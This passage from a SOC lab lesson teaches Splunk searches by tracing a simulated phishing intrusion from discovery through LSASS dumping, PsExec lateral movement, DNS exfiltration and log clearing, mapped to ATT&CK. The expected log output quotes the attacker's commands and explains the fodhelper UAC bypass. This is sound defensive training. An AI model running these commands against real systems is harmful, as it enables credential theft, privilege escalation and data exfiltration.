| `sort 0 _time` | Oldest first. `0` = sort *all* events (plain `sort` stops at 10,000). |
| `streamstats current=f last(_time) AS prev` | Walk the events in order; on each one, `prev` = the `_time` of the event before it (`current=f` excludes the current event). |
| `eval delta=_time-prev` | Seconds since the previous connection. |
| `stats count avg(delta) ... stdev(delta) ... min(delta) ... max(delta)` | Summarise all gaps in one row. |

**How this leads to the next step.** The beacon is a channel for commands. What did the attacker
actually *do* through it?

---

### Step 11 - Hands on keyboard

**The idea.** Once an attacker has a working implant, they start typing commands: who am I, who are the
admins, where are the servers. Every command the implant starts is a child process of the implant.
Mapping each one to an ATT&CK technique makes the report readable for other teams.

**What we're going to do.** List every process the implant started, in order.

**Do it.** In Splunk (**All time**):

```spl
`sysmon` EventID=1 ParentImage="*\\msteamsupd.exe" | sort _time | table _time Image CommandLine IntegrityLevel
```
<!-- expect: whoami; Domain Admins; nltest; ipconfig; net  view; fodhelper.exe; Set-MpPreference; MiniDump; pe.exe -->

**What you should see.** (`_time` shortened to time of day.)

```text
_time     Image                  CommandLine                                                                          IntegrityLevel
10:02:10  ...\cmd.exe            C:\Windows\system32\cmd.exe /c whoami  /all                                          Medium
10:02:27  ...\cmd.exe            C:\Windows\system32\cmd.exe /c net  group "Domain Admins" /domain                    Medium
10:02:56  ...\cmd.exe            C:\Windows\system32\cmd.exe /c nltest  /dclist:meridian.local                        Medium
10:03:25  ...\cmd.exe            C:\Windows\system32\cmd.exe /c ipconfig  /all                                        Medium
10:03:42  ...\cmd.exe            C:\Windows\system32\cmd.exe /c net  view \\SRV-FILE-01                               Medium
10:10:21  ...\fodhelper.exe      fodhelper.exe                                                                        Medium
10:11:40  ...\powershell.exe     "...\powershell.exe" -nop -w hidden -c "Set-MpPreference -DisableRealtimeMonitoring $true; Add-MpPreference -ExclusionPath C:\Users\Public"   High
10:15:03  ...\cmd.exe            C:\Windows\system32\cmd.exe /c rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 724 C:\Users\Public\lsass.dmp full   High
10:20:02  ...\cmd.exe            C:\Windows\system32\cmd.exe /c del C:\Users\Public\lsass.dmp                         High
10:38:12  C:\Users\Public\pe.exe C:\Users\Public\pe.exe \\SRV-FILE-01 -accepteula -u MERIDIAN\m.reyes -p Summer2026! -s cmd.exe   High
```

**What just happened.** Ten commands, mapped to ATT&CK:

| Time | Command | ATT&CK |
|---|---|---|
| 10:02:10 | `whoami /all` | T1033 System Owner/User Discovery |
| 10:02:27 | `net group "Domain Admins" /domain` | T1069.002 Domain Groups |
| 10:02:56 | `nltest /dclist:meridian.local` | T1482 Domain Trust Discovery |
| 10:03:25 | `ipconfig /all` | T1016 System Network Configuration Discovery |
| 10:03:42 | `net view \\SRV-FILE-01` | T1135 Network Share Discovery |
| 10:10:21 | `fodhelper.exe` | T1548.002 Bypass UAC |
| 10:11:40 | `Set-MpPreference -DisableRealtimeMonitoring $true; Add-MpPreference -ExclusionPath C:\Users\Public` | T1685 Disable or Modify Tools |
| 10:15:03 | `rundll32 comsvcs.dll, MiniDump 724 ...` | T1003.001 LSASS Memory |
| 10:20:02 | `del C:\Users\Public\lsass.dmp` | T1070.004 File Deletion |
| 10:38:12 | `pe.exe \\SRV-FILE-01 ... -s cmd.exe` | T1021.002 SMB/Admin Shares, T1569.002 Service Execution |

Note (ATT&CK v18+): the old "Defense Evasion" tactic was split into **Stealth** and **Defense
Impairment**; disabling Defender is now **T1685** and clearing event logs **T1685.005**.

The double spaces (`whoami  /all`) are how the implant built the command lines; search with wildcards
and they don't matter. Look at the last column: from 10:11:40 on, everything runs at **High** integrity.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `ParentImage="*\\msteamsupd.exe"` | Processes whose parent is the implant. |
| `sort _time` | Oldest first. |
| `IntegrityLevel` | Medium = normal user, High = administrator. |

**How this leads to the next step.** The implant jumped from Medium to High between 10:03 and 10:11,
right around `fodhelper.exe`. How?

---

### Step 12 - Getting admin rights: the UAC bypass

**The idea.** UAC (User Account Control) makes even an administrator run programs at Medium integrity
until they click "Yes". Some Windows programs **auto-elevate** without a prompt. `fodhelper.exe` is one,
and it reads a registry key in the *user's* part of the registry to decide what to launch. Write your
own program into that key, start fodhelper, and your program runs at High integrity with no prompt.

**What we're going to do.** Show the registry events on the `ms-settings` key and the process chain
around fodhelper.

**Do it.** In Splunk (**All time**), run each search:

```spl
`sysmon` (EventID=12 OR EventID=13) TargetObject="*ms-settings*" | sort _time | table _time EventID EventType Image TargetObject Details
```
<!-- expect: DelegateExecute; DeleteKey; ms-settings -->

```spl
`sysmon` EventID=1 (Image="*\\fodhelper.exe" OR ParentImage="*\\fodhelper.exe") | table _time ParentImage Image IntegrityLevel
```
<!-- expect: High; fodhelper.exe -->

**What you should see.**

```text
_time         EventID  EventType  Image                      TargetObject                                                              Details
10:10:20.000  13       SetValue   ...\update\msteamsupd.exe  HKU\S-1-5-21-...-1104_Classes\ms-settings\Shell\Open\command\(Default)       C:\Users\j.harlow\...\msteamsupd.exe
10:10:20.100  13       SetValue   ...\update\msteamsupd.exe  HKU\S-1-5-21-...-1104_Classes\ms-settings\Shell\Open\command\DelegateExecute (Empty)
10:10:24.000  12       DeleteKey  ...\update\msteamsupd.exe  HKU\S-1-5-21-...-1104_Classes\ms-settings\Shell\Open\command

_time         ParentImage                 Image                       IntegrityLevel
10:10:22.300  C:\Windows\System32\fodhelper.exe  ...\update\msteamsupd.exe  High
10:10:21.500  ...\update\msteamsupd.exe   C:\Windows\System32\fodhelper.exe  Medium
```

**What just happened.** At **10:10:20** the implant set `HKCU\Software\Classes\ms-settings\Shell\Open\command`
(Default) to its own path, plus an empty `DelegateExecute` value. At 10:10:21 it ran `fodhelper.exe`.
fodhelper auto-elevates and reads that key, so at 10:10:22 it launched a **second copy of msteamsupd.exe
with High integrity**. At **10:10:24** the key was deleted (Sysmon **12**, the one registry delete of the
day from lesson 02) to hide the trick. Technique: **T1548.002 Bypass User Account Control**.

j.harlow was a local administrator on her own workstation - that is what made the bypass possible.
(`HKU\<SID>_Classes` in Sysmon is the same place as `HKCU\Software\Classes`.)

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `(EventID=12 OR EventID=13)` | Registry key create/delete and value set. |
| `TargetObject="*ms-settings*"` | Anything under the `ms-settings` key. |
| `EventType` | Sysmon's sub-type: `SetValue`, `DeleteKey`... |
| `(Image="*\\fodhelper.exe" OR ParentImage="*\\fodhelper.exe")` | fodhelper itself, and whatever it started. |

**How this leads to the next step.** High integrity is what you need to read LSASS. Remember the domain
admin who RDP'd into this machine at 08:47 (lesson 02, step 10)?

---

### Step 13 - Credential theft, and the upload

**The idea.** LSASS holds the credentials of everyone who logged on since boot. Dumping its memory to a
file and taking the file home lets an attacker extract passwords and hashes offline. Attackers usually
switch off antivirus first, then dump, then exfiltrate the dump, then delete it.

**What we're going to do.** Show the dump (three Sysmon event types), the Defender tampering just
before, and the large transfer right after.

**Do it.** In Splunk (**All time**), run each search:

```spl
`sysmon` (EventID=10 OR (EventID=11 TargetFilename="*lsass.dmp") OR (EventID=1 CommandLine="*MiniDump*"))
| sort _time | table _time EventID Image SourceImage TargetImage GrantedAccess TargetFilename CommandLine
```
<!-- expect: lsass.exe; 0x1FFFFF; lsass.dmp; comsvcs.dll -->

```spl
index=wineventlog source="*Windows Defender*" | table _time Computer EventID
```
<!-- expect: 5001; 5007 -->

```spl
`zeek(conn)` | where 'id.resp_h'="203.0.113.66" | sort - orig_bytes | head 1 | table _time id.orig_h id.resp_h orig_bytes duration
```
<!-- expect: 3200200; 10.10.20.57 -->

**What you should see.**

```text
_time         EventID  Image                             SourceImage                       TargetImage                    GrantedAccess  TargetFilename             CommandLine
10:15:03.000  1        C:\Windows\System32\cmd.exe                                                                                                                cmd.exe /c rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 724 C:\Users\Public\lsass.dmp full
10:15:03.300  1        C:\Windows\System32\rundll32.exe                                                                                                           rundll32.exe  C:\Windows\System32\comsvcs.dll, MiniDump 724 C:\Users\Public\lsass.dmp full
10:15:03.600  10                                         C:\Windows\System32\rundll32.exe  C:\Windows\System32\lsass.exe  0x1FFFFF
10:15:05.400  11       C:\Windows\System32\rundll32.exe                                                                                    C:\Users\Public\lsass.dmp

_time         Computer                  EventID
10:11:41.200  WS-FIN-07.meridian.local  5007
10:11:41.000  WS-FIN-07.meridian.local  5001

_time         id.orig_h    id.resp_h     orig_bytes  duration
10:16:31.000  10.10.20.57  203.0.113.66  3200200     2.1089210510253906
```

**What just happened.** In order:

- **10:11:40-41**: PowerShell turned off Defender real-time protection and excluded `C:\Users\Public`.
  Defender logged it: **5001** (real-time protection disabled) and **5007** (settings changed).
- **10:15:03**: `rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 724 C:\Users\Public\lsass.dmp full`:
  a built-in Windows DLL used to dump **LSASS (PID 724)**. Sysmon **10** shows rundll32 opening
  lsass.exe with `GrantedAccess 0x1FFFFF` (full access); Sysmon **11** shows `C:\Users\Public\lsass.dmp`
  written. **T1003.001** LSASS Memory. No malware needed - "living off the land".
- **10:16:31**: a **3.2 MB** (3,200,200 bytes) upload to the C2 (`/api/v2/upload`): the dump leaving
  the network (**T1041** Exfiltration Over C2 Channel). This extra connection is one of the short gaps you
saw in step 10.
- **10:20:02**: the dump file deleted (step 11).

LSASS held the credentials of everyone logged on since boot - including **m.reyes, the domain admin**
who RDP'd in at 08:47.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `(EventID=10 OR (EventID=11 TargetFilename="*lsass.dmp") OR (EventID=1 CommandLine="*MiniDump*"))` | Three different conditions, each in its own parentheses. |
| `SourceImage` / `TargetImage` / `GrantedAccess` | Sysmon 10 fields: who opened which process, with which rights. |
| `source="*Windows Defender*"` | The Defender operational log. |
| `where 'id.resp_h'="203.0.113.66"` | In `where`/`eval`, field names with dots must be in **single** quotes; values in double quotes. |
| `sort - orig_bytes \| head 1` | The biggest upload. |

**How this leads to the next step.** The attacker now has a domain admin's credentials. Where did they
use them?

---

### Step 14 - Lateral movement

**The idea.** PsExec is a Microsoft tool that runs commands on another machine by copying a service to
it over the `ADMIN$` share. Admins use it; so do attackers, often renamed so name-based rules miss it.
A strong finding rests on several **independent** pieces of evidence from different logs.

**What we're going to do.** Find the renamed PsExec, then the logon, share access and service install
it causes on both ends.

**Do it.** In Splunk (**All time**), run each search:

```spl
`sysmon` EventID=1 OriginalFileName="psexec.c" | table _time Computer Image CommandLine
```
<!-- expect: pe.exe; Summer2026!; PsExec.exe -->

```spl
`winsec` (EventID=4648) OR (EventID=4624 LogonType=3 AuthenticationPackageName=NTLM Computer="SRV-FILE-01*") OR (EventID=5140 ShareName="*ADMIN$")
| table _time Computer EventID SubjectUserName TargetUserName IpAddress TargetServerName ShareName
```
<!-- expect: 4648; m.reyes; SRV-FILE-01; ADMIN$ -->

```spl
`winsys` EventID=7045 | table _time Computer ServiceName ImagePath AccountName
```
<!-- expect: PSEXESVC; SRV-FILE-01.meridian.local; WS-SALES-11.meridian.local -->

**What you should see.**

```text
_time     Computer                  Image                                  CommandLine
15:20:11  WS-IT-01.meridian.local   C:\Tools\SysinternalsSuite\PsExec.exe  C:\Tools\SysinternalsSuite\PsExec.exe \\WS-SALES-11 -s cmd /c gpupdate /force
10:38:12  WS-FIN-07.meridian.local  C:\Users\Public\pe.exe                 C:\Users\Public\pe.exe \\SRV-FILE-01 -accepteula -u MERIDIAN\m.reyes -p Summer2026! -s cmd.exe

_time         Computer                    EventID  SubjectUserName  TargetUserName  IpAddress    TargetServerName  ShareName
10:38:12.500  SRV-FILE-01.meridian.local  5140     m.reyes                          10.10.20.57                    \\*\ADMIN$
10:38:12.400  SRV-FILE-01.meridian.local  4624     -                m.reyes         10.10.20.57
10:38:12.200  WS-FIN-07.meridian.local    4648     j.harlow         m.reyes         10.10.10.20  SRV-FILE-01
15:20:11.500  WS-SALES-11.meridian.local  5140     m.reyes                          10.10.20.11                    \\*\ADMIN$

_time         Computer                    ServiceName  ImagePath                  AccountName
15:20:12.200  WS-SALES-11.meridian.local  PSEXESVC     %SystemRoot%\PSEXESVC.exe  LocalSystem
10:38:13.200  SRV-FILE-01.meridian.local  PSEXESVC     %SystemRoot%\PSEXESVC.exe  LocalSystem
```

**What just happened.** At **10:38:12** the elevated implant ran
`C:\Users\Public\pe.exe \\SRV-FILE-01 -accepteula -u MERIDIAN\m.reyes -p Summer2026! -s cmd.exe`.
Four independent pieces of evidence:

1. **Sysmon 1**: `pe.exe` has `OriginalFileName = psexec.c` - **PsExec renamed** (T1036.003). The
   implant dropped it at 10:36:50 (Sysmon 11, T1570 Lateral Tool Transfer).
2. **Security 4648 on WS-FIN-07**: j.harlow's session used **m.reyes'** explicit credentials for
   SRV-FILE-01.
3. **Security 4624 on SRV-FILE-01**: network logon (type 3, NTLM) for m.reyes from 10.10.20.57 (WS-FIN-07),
   plus **5140** access to `\\*\ADMIN$`.
4. **System 7045 on SRV-FILE-01**: service **PSEXESVC** installed; Sysmon shows `PSEXESVC.exe` starting
   `cmd.exe` as SYSTEM (step 15).

**The worst part:** the domain admin's **password in clear text** on the command line. It is now in
every log that collected it: reset it immediately.

Also note the **15:20** rows: m.reyes' own PsExec from WS-IT-01 to WS-SALES-11, with the real
`PsExec.exe` path and a `gpupdate`. Same event IDs, legitimate admin work. The same event can be benign
or malicious; context decides.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `OriginalFileName="psexec.c"` | The name compiled into the file. Renaming the file doesn't change it. |
| `(EventID=4648) OR (...) OR (...)` | Three event types, each with its own filters, in parentheses. |
| `AuthenticationPackageName=NTLM` | How the logon was authenticated. |
| `ShareName="*ADMIN$"` | The hidden admin share (remote administration). |
| `` `winsys` EventID=7045 `` | "A service was installed" in the System log. |

**How this leads to the next step.** The attacker now has a SYSTEM shell on the file server that holds
the Finance share. What did they do there?

---

### Step 15 - The file server: accounts, archive, exfiltration, clean-up

**The idea.** On the target, follow the same parent-child logic: everything started by the PsExec
service and the shell it opened. Then confirm on the domain controller, and check the DNS pattern you
spotted in lesson 02.

**What we're going to do.** List the attacker's commands on SRV-FILE-01, the account changes on DC01,
and summarise the DNS exfiltration.

**Do it.** In Splunk (**All time**), run each search:

```spl
`sysmon` EventID=1 Computer="SRV-FILE-01*" User="NT AUTHORITY\\SYSTEM" (ParentImage="*\\cmd.exe" OR ParentImage="*\\PSEXESVC.exe")
| sort _time | table _time ParentImage Image CommandLine
```
<!-- expect: svc_bkp; Domain Admins; rar.exe; dnsx.ps1; wevtutil -->

```spl
`winsec` EventID IN (4720, 4728, 1102) | table _time Computer EventID SubjectUserName TargetUserName MemberName
```
<!-- expect: DC01.meridian.local; svc_bkp; Domain Admins; 1102 -->

```spl
`sysmon` EventID=22 Computer="SRV-FILE-01*" QueryName="*.t.exfil-dns.test"
| stats count dc(QueryName) AS unique min(_time) AS first max(_time) AS last by Image
| eval first=strftime(first, "%H:%M:%S"), last=strftime(last, "%H:%M:%S")
```
<!-- expect: 636; powershell.exe -->

**What you should see.**

```text
_time     ParentImage              Image                    CommandLine
10:38:13  C:\Windows\PSEXESVC.exe  ...\cmd.exe              cmd.exe
10:52:30  ...\cmd.exe              ...\net.exe              net user svc_bkp P@ssw0rd!2026 /add /domain
10:52:44  ...\cmd.exe              ...\net.exe              net group "Domain Admins" svc_bkp /add /domain
11:05:10  ...\cmd.exe              ...\WinRAR\rar.exe       "C:\Program Files\WinRAR\rar.exe" a -hp1qaz@WSX -r C:\PerfLogs\q4.rar D:\Shares\Finance\*
11:20:00  ...\cmd.exe              ...\powershell.exe       powershell.exe -nop -w hidden -ep bypass -File C:\PerfLogs\dnsx.ps1 -f C:\PerfLogs\q4.rar -d t.exfil-dns.test -s 203.0.113.53
11:55:40  ...\cmd.exe              ...\wevtutil.exe         wevtutil  cl Security

_time     Computer                    EventID  SubjectUserName  TargetUserName  MemberName
11:55:40  SRV-FILE-01.meridian.local  1102     SRV-FILE-01$
10:52:45  DC01.meridian.local         4728     m.reyes          Domain Admins   CN=svc_bkp,CN=Users,DC=meridian,DC=local
10:52:31  DC01.meridian.local         4720     m.reyes          svc_bkp

Image                                                      count  unique  first     last
C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe  636    636     11:20:00  11:47:58
```

**What just happened.** Between 10:38 and 11:56 on SRV-FILE-01:

- **10:52:30-44** - a backdoor account **`svc_bkp`** created and added to **Domain Admins**, using
  m.reyes' identity. DC01 confirms with **4720** (account created) and **4728** (added to group).
  (T1136.002 Create Domain Account, T1098 Account Manipulation)
- **11:05:10** - the Finance share `D:\Shares\Finance\*` packed into `C:\PerfLogs\q4.rar` with a
  password (`-hp`) so content inspection can't read it (T1560.001 Archive via Utility).
- **11:20:00-11:47:58** - `dnsx.ps1` sends the archive out as **636 DNS TXT queries**, every one a unique
  name under `t.exfil-dns.test`, via the resolver 203.0.113.53 (T1048.003 Exfiltration Over Unencrypted
  Non-C2 Protocol). That explains lesson 02's 636 unique names.
- **11:55:40** - `wevtutil cl Security` clears the Security log; event **1102** records it (T1685.005).

**Why can you still see SRV-FILE-01's events after the log was cleared?** They were forwarded to the
SIEM as they happened. Clearing a local log only removes the local copy - which is exactly why central
log collection matters. The 1102 event itself is a high-fidelity alert.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `User="NT AUTHORITY\\SYSTEM"` | Processes running as SYSTEM (`\\` = one escaped backslash). |
| `(ParentImage="*\\cmd.exe" OR ParentImage="*\\PSEXESVC.exe")` | Started by the PsExec service or by the shell it opened. |
| `EventID IN (4720, 4728, 1102)` | A list of IDs; shorter than three `OR`s. |
| `MemberName` | 4728: who was added to the group. |
| `QueryName="*.t.exfil-dns.test"` | Every name under the exfiltration domain. |
| `dc(QueryName) AS unique` | Distinct names: 636 of 636 means no repeats. |

**How this leads to the next step.** You have every piece. Last step: put them into one search and one
timeline that someone else can read in two minutes.

---

### Step 16 - The whole intrusion in one timeline

**The idea.** A timeline is the core of every incident report: time, host, what happened, technique.
One search that pulls the key events from every source, sorted by time, is both your evidence and your
draft. Each `OR` branch in parentheses selects one kind of key event (step 2).

**What we're going to do.** Run one search across email, Sysmon, Security, System, Defender and Zeek,
then write the timeline with ATT&CK IDs.

**Do it.** In Splunk (**All time**):

```spl
(`email` "AttachmentNames{}"="*.xlsm" Status=Delivered)
 OR (`sysmon` EventID=1 Computer="WS-FIN-07*" (ParentImage="*\\OUTLOOK.EXE" OR (ParentImage="*\\EXCEL.EXE" Image="*\\cmd.exe") OR Image="*\\msteamsupd.exe" OR ParentImage="*\\msteamsupd.exe"))
 OR (`sysmon` EventID=13 Details="*msteamsupd.exe")
 OR (`sysmon` EventID=10)
 OR (`sysmon` EventID=1 Computer="SRV-FILE-01*" (ParentImage="*\\PSEXESVC.exe" OR ParentImage="*\\cmd.exe"))
 OR (index=wineventlog source="*Windows Defender*" EventID=5001)
 OR (`winsec` EventID IN (4648, 4698, 4720, 4728, 1102))
 OR (`winsec` EventID=4624 (LogonType=10 OR TargetUserName=svc_bkp))
 OR (`winsys` EventID=7045 Computer="SRV-FILE-01*")
 OR (`zeek(conn)` id.resp_h=203.0.113.66 orig_bytes>1000000)
| eval tod=strftime(_time, "%H:%M:%S")
| eval where=coalesce(Computer, 'id.orig_h', RecipientAddress)
| eval what=coalesce(CommandLine, TargetImage, TargetObject, ServiceName, TaskName, Subject, signature.": ".TargetUserName, signature, orig_bytes." bytes sent to ".'id.resp_h')
| sort _time
| table tod where EventID what
```
<!-- expect: ACTION REQUIRED; m.reyes; TeamsUpdater; OneDriveSync Health; 3200200; PSEXESVC; svc_bkp; wevtutil -->

**What you should see.** (37 rows; a selection, long values shortened.)

```text
tod       where                         EventID  what
08:47:05  WS-FIN-07.meridian.local      4624     An account was successfully logged on: m.reyes
09:12:07  j.harlow@meridianfreight.com           ACTION REQUIRED: Q4 Payroll Adjustment - review before Friday
...       (3 more recipients)
09:31:22  WS-FIN-07.meridian.local      1        "...\EXCEL.EXE" "...\Content.Outlook\8XK2QJ4M\Q4_Payroll_Adjustment.xlsm"
09:31:40  WS-FIN-07.meridian.local      1        C:\Windows\System32\cmd.exe /c powershell -nop -w hidden -enc SQBFAFgA...
09:31:52  WS-FIN-07.meridian.local      13       HKU\...\CurrentVersion\Run\TeamsUpdater
09:31:56  WS-FIN-07.meridian.local      4698     \Microsoft\Windows\OneDriveSync Health
...       (implant start, discovery, UAC bypass)
10:11:41  WS-FIN-07.meridian.local      5001     Real-time protection is disabled
10:15:03  WS-FIN-07.meridian.local      10       C:\Windows\System32\lsass.exe
10:16:31  10.10.20.57                            3200200 bytes sent to 203.0.113.66
10:38:12  WS-FIN-07.meridian.local      4648     A logon was attempted using explicit credentials: m.reyes
10:38:13  SRV-FILE-01.meridian.local    7045     PSEXESVC
10:52:31  DC01.meridian.local           4720     A user account was created: svc_bkp
10:52:45  DC01.meridian.local           4728     A member was added to a security-enabled global group: Domain Admins
11:05:10  SRV-FILE-01.meridian.local    1        "C:\Program Files\WinRAR\rar.exe" a -hp1qaz@WSX -r C:\PerfLogs\q4.rar D:\Shares\Finance\*
11:20:00  SRV-FILE-01.meridian.local    1        powershell.exe -nop -w hidden -ep bypass -File C:\PerfLogs\dnsx.ps1 ... -d t.exfil-dns.test
11:55:40  SRV-FILE-01.meridian.local    1        wevtutil  cl Security
11:55:40  SRV-FILE-01.meridian.local    1102     The audit log was cleared
13:15:02  DC01.meridian.local           4624     An account was successfully logged on: svc_bkp
```

**What just happened.** One search, the whole story. The last row is new: at **13:15:02** the backdoor
account `svc_bkp` logged on to DC01 (network logon, NTLM) from 10.10.20.57 - WS-FIN-07, through the
implant (the `10.10.10.10:445` connection in step 9). The attacker came back with the account they
created. Written as a timeline:

| Time (UTC) | Host | What happened | ATT&CK |
|---|---|---|---|
| 08:47:05 | WS-FIN-07 | m.reyes (domain admin) RDPs in from WS-IT-01 | (precondition) |
| 09:12:07 | email | Phish with `Q4_Payroll_Adjustment.xlsm` to 5 finance users (4 delivered) | T1566.001 |
| 09:31:22 | WS-FIN-07 | j.harlow opens the attachment in Excel | T1204.002 |
| 09:31:40 | WS-FIN-07 | Macro → cmd → hidden encoded PowerShell | T1059.001, T1059.003 |
| 09:31:47 | WS-FIN-07 | Implant `msteamsupd.exe` downloaded and written | T1105 |
| 09:31:52 | WS-FIN-07 | Run key `TeamsUpdater` + scheduled task | T1547.001, T1053.005 |
| 09:32:05 | WS-FIN-07 | C2 beacon every ~60 s to sync.cloudmetrics-api.test | T1071.001 |
| 10:02:10 | WS-FIN-07 | Discovery (whoami, net group, nltest, ipconfig, net view) | T1033, T1069.002, T1482, T1016, T1135 |
| 10:10:20 | WS-FIN-07 | fodhelper UAC bypass → High integrity | T1548.002 |
| 10:11:40 | WS-FIN-07 | Defender real-time protection disabled | T1685 |
| 10:15:03 | WS-FIN-07 | LSASS dumped with comsvcs.dll | T1003.001 |
| 10:16:31 | WS-FIN-07 | 3.2 MB dump uploaded to C2 | T1041 |
| 10:38:12 | WS-FIN-07 → SRV-FILE-01 | Renamed PsExec with m.reyes' password | T1021.002, T1569.002, T1036.003 |
| 10:52:31 | DC01 | `svc_bkp` created and added to Domain Admins | T1136.002, T1098 |
| 11:05:10 | SRV-FILE-01 | Finance share archived with a password (`rar -hp`) | T1560.001 |
| 11:20-11:48 | SRV-FILE-01 | 636 DNS TXT queries to t.exfil-dns.test via 203.0.113.53 | T1048.003 |
| 11:55:40 | SRV-FILE-01 | Security log cleared | T1685.005 |
| 13:15:02 | DC01 | `svc_bkp` used from WS-FIN-07 (NTLM, 4624) | T1078.002 |

Every row is backed by a search in this lesson.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `email` branch | The four delivered phishing emails. |
| first `sysmon` EventID=1 branch (WS-FIN-07) | Outlook's child (Excel), Excel's cmd, the implant itself, and everything the implant started. |
| `sysmon` EventID=13 branch | The Run key and UAC-bypass registry writes. |
| `sysmon` EventID=10 branch | The LSASS access. |
| second `sysmon` EventID=1 branch (SRV-FILE-01) | The attacker's commands on the file server. |
| `winsec`, `winsys`, Defender and `zeek(conn)` branches | 4648, 4698, 4720, 4728, 1102, the RDP and `svc_bkp` logons, PSEXESVC, 5001, the big upload. |
| `( ... ) OR ( ... )` | Each branch is complete on its own; `OR` keeps an event if any branch matches. |
| `orig_bytes>1000000` | In the search part, a numeric comparison: connections that sent over 1 MB. |
| `eval where=coalesce(Computer, 'id.orig_h', RecipientAddress)` | One "where" column: host, source IP, or mailbox. |
| `signature.": ".TargetUserName` | `.` joins text. If `TargetUserName` is missing the whole piece is empty and `coalesce` moves on to plain `signature`. |
| `orig_bytes." bytes sent to ".'id.resp_h'` | Builds a sentence for the Zeek row. |

**How this leads to the next step.** You told the story from Splunk. Lesson 04 tells it again from the
Microsoft side, in KQL, against the Sentinel and Defender XDR tables - and checks you get the same answers.

---

## What you learned

- **Props precedence:** `[source::WinEventLog...]` with `KV_MODE=none` in `system/default` would beat
  `[sysmon:json]`; the lab app overrides the same `source::` stanza with `KV_MODE = json`. Check with
  `| rest ... conf-props` and `btool --debug`.
- **SPL precedence:** `OR` is evaluated before the implicit `AND`. Use parentheses.
- **Macros:** `` `sysmon` ``, `` `winsec` ``, `` `winsys` ``, `` `zeek(conn)` ``, `` `email` ``, and the
  enrichment macros `` `ti_match(field)` `` and `` `asset_enrich(field)` ``. Ctrl+Shift+E expands them.
- **Commands:** `table`, `stats` (`count`, `dc`, `values`, `min`, `max`, `avg`, `stdev`, `sum`), `eval`
  (`strftime`, `coalesce`, `.`), `where`, `sort` / `sort 0`, `streamstats`, `rename`, `head`, `lookup`
  via macros, `inputlookup`, `rest`, subsearches.
- **The intrusion:** phish (09:12) → macro (09:31) → QuillBeacon implant with two persistence mechanisms →
  60 s beacon (±10 % jitter) → discovery → UAC bypass → Defender off → LSASS dump → 3.2 MB upload →
  renamed PsExec with m.reyes' clear-text password → `svc_bkp` Domain Admin → Finance archive → DNS
  exfiltration (636 queries) → log cleared → `svc_bkp` back on DC01 at 13:15.

## Practice on your own

**1. Besides the C2 server, which other host did the implant connect to, and when?**

<details><summary>Answer</summary>

```spl
`sysmon` EventID=3 Image="*\\msteamsupd.exe" DestinationIp!="203.0.113.66"
| table _time DestinationIp DestinationPort
```
<!-- expect: 10.10.10.10; 445 -->

`10.10.10.10` (DC01) on port 445 (SMB) at 13:15:02: the same second `svc_bkp` logged on to DC01. The
attacker used the implant to reach the domain controller with the backdoor account.
</details>

**2. Which URLs and user agent did the implant use? (Hint: `` `zeek(http)` ``.)**

<details><summary>Answer</summary>

```spl
`zeek(http)` id.resp_h=203.0.113.66 | stats count by method uri user_agent
```
<!-- expect: /api/v2/telemetry; /api/v2/upload; 865 -->

`POST /api/v2/telemetry` 865 times (the beacon), `POST /api/v2/upload` once (the LSASS dump) and
`GET /api/v2/res/pe` once (downloading PsExec, just before 10:36:50). User agent
`Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1; Trident/4.0)`: Internet Explorer 8 on Windows 7,
in a 2026 network running Windows 11 - an obvious fake.
</details>

**3. In which hour did WS-FIN-07 start the most processes?**

<details><summary>Answer</summary>

```spl
`sysmon` EventID=1 Computer="WS-FIN-07*"
| eval hour=strftime(_time, "%H")
| stats count by hour
| sort - count
| head 1
```
<!-- expect: 10; 27 -->

Hour `10` (10:00-10:59 UTC) with 27 processes: the attacker's busiest hour (discovery, UAC bypass,
Defender, LSASS, PsExec). A quiet workstation normally starts 1-12 per hour.
</details>

**4. Does any threat-intel IP show up in the Zeek connection log?**

<details><summary>Answer</summary>

```spl
`zeek(conn)` | `ti_match(id.resp_h)` | where isnotnull(ti_threat) | stats count by id.resp_h ti_threat
```
<!-- expect: 203.0.113.66; QuillBeacon C2; 867 -->

Only `203.0.113.66`, **QuillBeacon C2**, 867 connections - matching Sysmon exactly (step 9).
</details>

## Clean up

When you are done with this lesson, in PowerShell in `$HOME\soc-lab`:

```powershell
.\lab lesson stop 03
```

This stops the services this lesson started, resets the lesson's state and frees the memory. Splunk's
data is kept, so the next start is quick. `.\lab lesson stop 03 --wipe` also deletes the stored data,
so the next start rebuilds everything from scratch.

## Next lesson: [04 - KQL in Microsoft Sentinel and Defender XDR](04-kql-sentinel-defender.md)
